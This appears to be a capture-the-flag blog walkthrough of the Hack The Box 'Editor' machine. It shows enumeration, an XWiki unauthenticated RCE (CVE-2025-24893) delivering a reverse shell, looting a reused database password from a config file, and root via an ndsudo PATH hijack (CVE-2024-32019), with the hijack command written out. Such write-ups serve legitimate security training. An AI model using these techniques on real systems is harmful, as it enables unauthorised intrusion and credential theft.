---
title: "Hackthebox Editor Walkthrough"
description: "Hackthebox Editor Walkthrough"
date: 2026-12-01 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Editor,Walkthrough,Linux]
image :
    path : /assets/img/editor/banner.png
---

- Editor is a Linux Medium Level Machine running an XWiki instance . we exploit an unauthenticated remote code execution in XWiki to land a shell , loot a reused database password to pivot to the oliver user , and finally abuse a vulnerable netdata helper binary to escalate to root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- starting with nmap .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Editor]
└─$ nmap -sC -sV -p- 10.129.9.28 --min-rate=5000 -oN editor.nmap
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://editor.htb/
8080/tcp open  http    Jetty 10.0.20
| http-title: XWiki - Main - Intro
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

- so there is an nginx site on 80 and an XWiki instance on 8080 served by Jetty . i added editor.htb to my hosts file and fuzzed for subdomains , turning up a wiki vhost that points to the XWiki app .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Editor]
└─$ ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://FUZZ.editor.htb/
wiki                    [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 108ms]
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the XWiki version here ( 15.10.8 ) is vulnerable to CVE-2025-24893 , an unauthenticated RCE in the SolrSearch endpoint that lets us inject a groovy payload . i used a public exploit to deliver a reverse shell and caught a shell as the xwiki user .

```
[?] Enter target URL: http://wiki.editor.htb
[?] Enter your IP address (for reverse shell): 10.10.14.69
[?] Enter the port number: 1234
[+] Exploit delivered successfully! Check your listener.
```

```
xwiki@editor:/home$ ls
oliver
```

- the box has a single home user oliver . the xwiki app keeps its database credentials in a hibernate config , so i went and read it .

```
xwiki@editor:/etc/xwiki$ cat hibernate.cfg.xml
    <property name="hibernate.connection.username">xwiki</property>
    <property name="hibernate.connection.password">theEd1t0rTeam99</property>
```

- that database password turned out to be reused by oliver , so i just ssh'd in as him and grabbed the user flag .

```
┌──(kali㉿kali)-[~/…/CVE-2025-24893-XWiki-Unauthenticated-RCE-Exploit-POC]
└─$ ssh oliver@10.129.9.28                                         
oliver@editor:~$ cat user.txt 
```

```
oliver:theEd1t0rTeam99
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- oliver cannot run sudo , but linpeas showed that he is a member of the netdata group , and netdata ships a setuid helper called ndsudo . ndsudo is vulnerable to CVE-2024-32019 , where it calls external binaries like nvme using a relative name and trusts the PATH , so we can plant our own nvme binary earlier in the PATH and have it executed as root .

```
╔══════════╣ My user
uid=1000(oliver) gid=1000(oliver) groups=1000(oliver),999(netdata)
```

- so i compiled a small malicious nvme binary that spawns a reverse shell , dropped it in a writable directory and ran ndsudo with my directory prepended to the PATH .

```
oliver@editor:/tmp$ PATH=$(pwd):$PATH /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo nvme-list
```

- ndsudo executed my fake nvme as root and my listener caught the shell . root flag secured .

```
root@editor:/tmp# whoami
root
root@editor:/tmp# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
